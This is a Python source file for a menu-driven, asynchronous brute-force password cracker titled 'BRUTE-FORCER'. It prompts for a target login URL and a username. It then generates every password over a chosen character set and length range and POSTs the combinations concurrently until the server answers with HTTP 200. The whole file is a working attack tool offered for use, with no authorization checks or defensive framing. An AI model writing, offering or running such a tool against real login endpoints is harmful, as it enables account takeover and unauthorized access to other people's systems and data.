import asyncio
import aiohttp
from itertools import product
from colorama import init, Fore, Style

# Initialize colorama
init(autoreset=True)

# -------- Banner --------
BANNER = (
    Fore.GREEN
    + r"""
 @@@@@@@  @@@@@@@  @@@  @@@ @@@@@@@ @@@@@@@@          @@@@@@@@  @@@@@@  @@@@@@@   @@@@@@@ @@@@@@@@ @@@@@@@ 
 @@!  @@@ @@!  @@@ @@!  @@@   @@!   @@!               @@!      @@!  @@@ @@!  @@@ !@@      @@!      @@!  @@@
 @!@!@!@  @!@!!@!  @!@  !@!   @!!   @!!!:!   @!@!@!@! @!!!:!   @!@  !@! @!@!!@!  !@!      @!!!:!   @!@!!@! 
 !!:  !!! !!: :!!  !!:  !!!   !!:   !!:               !!:      !!:  !!! !!: :!!  :!!      !!:      !!: :!! 
 :: : ::   :   : :  :.:: :     :    : :: :::           :        : :. :   :   : :  :: :: : : :: :::  :   : :                                                                                      
"""
)

# -------- Global Config --------
TARGET_URL = ""
USERNAME = ""
ascii_char = ""
min_length = 4
max_length = 6
concurrent_requests = 10
sem = asyncio.Semaphore(concurrent_requests)
timeout = 5

# -------- Character Sets --------
lowercase = "abcdefghijklmnopqrstuvwxyz"
uppercase = "ABCDEFGHIJKLMNOPQRSTUVWXYZ"
digits = "0123456789"
symbols = "!@#$%^&*()-_=+[]{}|;:',.<>?/"


# -------- Password Generator --------
async def gen_pass(length):
    for combo in product(ascii_char, repeat=length):
        await asyncio.sleep(0)
        yield "".join(combo)


# -------- Send Request --------
async def send_request(session, password):
    async with sem:
        payload = {"username": USERNAME, "password": password}
        try:
            async with session.post(
                TARGET_URL, json=payload, timeout=timeout
            ) as response:
                text = await response.text()
                return password, response.status, text
        except asyncio.TimeoutError:
            return password, 408, "Request Timeout"
        except aiohttp.ClientError as e:
            return password, 500, f"Client Error: {e}"


# -------- Brute Force --------
async def brute_force():
    async with aiohttp.ClientSession() as session:
        print(f"\n{Fore.CYAN}[INFO] Starting brute force attack...")
        for length in range(min_length, max_length + 1):
            async for password in gen_pass(length):
                pasw, status, response_text = await send_request(session, password)

                if status == 200:
                    print(f"\n{Fore.GREEN}[SUCCESS] Password found: {pasw}")
                    return
                elif status == 404:
                    print(f"\n{Fore.YELLOW}[INFO] Page not found for password: {pasw}")
                elif status == 408:
                    print(f"\n{Fore.RED}[TIMEOUT] Password: {pasw}")
                elif status == 500:
                    print(f"\n{Fore.MAGENTA}[ERROR] Server error for password: {pasw}")


# -------- Menu --------
def menu():
    global TARGET_URL, USERNAME, min_length, max_length, ascii_char, concurrent_requests, sem
    print(BANNER)

    # Ask URL and username first
    while not TARGET_URL:
        TARGET_URL = input(
            Fore.YELLOW + "\nEnter Target URL (include http:// or https://): "
        ).strip()
    while not USERNAME:
        USERNAME = input(Fore.YELLOW + "Enter Username: ").strip()

    while True:
        print(Fore.CYAN + "\nMenu Options:")
        print(Fore.GREEN + "1. Set Target URL (Current: {})".format(TARGET_URL))
        print(Fore.GREEN + "2. Set Username (Current: {})".format(USERNAME))
        print(
            Fore.GREEN
            + "3. Set Password Length Range (Current: {}-{})".format(
                min_length, max_length
            )
        )
        print(
            Fore.GREEN
            + "4. Set Characters (Lowercase, Uppercase, Digits, Symbols, All, Custom)"
        )
        print(
            Fore.GREEN
            + "5. Set Number of Concurrent Requests (Current: {})".format(
                concurrent_requests
            )
        )
        print(Fore.RED + "6. Start Brute Force")
        print(Fore.MAGENTA + "7. Exit")

        choice = input(Fore.CYAN + "\nEnter your choice: ").strip()

        if choice == "1":
            TARGET_URL = input(
                Fore.YELLOW + "\nEnter Target URL (include http:// or https://): "
            ).strip()
        elif choice == "2":
            USERNAME = input(Fore.YELLOW + "\nEnter Username: ").strip()
        elif choice == "3":
            min_length = int(input(Fore.YELLOW + "\nEnter Minimum Password Length: "))
            max_length = int(input(Fore.YELLOW + "Enter Maximum Password Length: "))
        elif choice == "4":
            print(Fore.CYAN + "\nOptions:")
            print(Fore.GREEN + "1. Lowercase letters")
            print(Fore.GREEN + "2. Uppercase letters")
            print(Fore.GREEN + "3. Digits")
            print(Fore.GREEN + "4. Symbols")
            print(Fore.GREEN + "5. All of the above")
            print(Fore.GREEN + "6. Custom")
            char_choice = input(Fore.CYAN + "\nEnter option: ").strip()
            if char_choice == "1":
                ascii_char = lowercase
            elif char_choice == "2":
                ascii_char = uppercase
            elif char_choice == "3":
                ascii_char = digits
            elif char_choice == "4":
                ascii_char = symbols
            elif char_choice == "5":
                ascii_char = lowercase + uppercase + digits + symbols
            elif char_choice == "6":
                ascii_char = input(
                    Fore.YELLOW + "\nEnter your custom characters: "
                ).strip()
            else:
                print(Fore.RED + "\nInvalid choice!")
        elif choice == "5":
            concurrent_requests = int(
                input(Fore.YELLOW + "\nEnter number of concurrent requests: ")
            )
            sem = asyncio.Semaphore(concurrent_requests)
        elif choice == "6":
            if not ascii_char:
                print(Fore.RED + "\nPlease set characters to use first!")
            else:
                asyncio.run(brute_force())
        elif choice == "7":
            print(Fore.MAGENTA + "\nExiting...")
            break
        else:
            print(Fore.RED + "\nInvalid choice! Try again.")


# -------- Main --------
if __name__ == "__main__":
    menu()
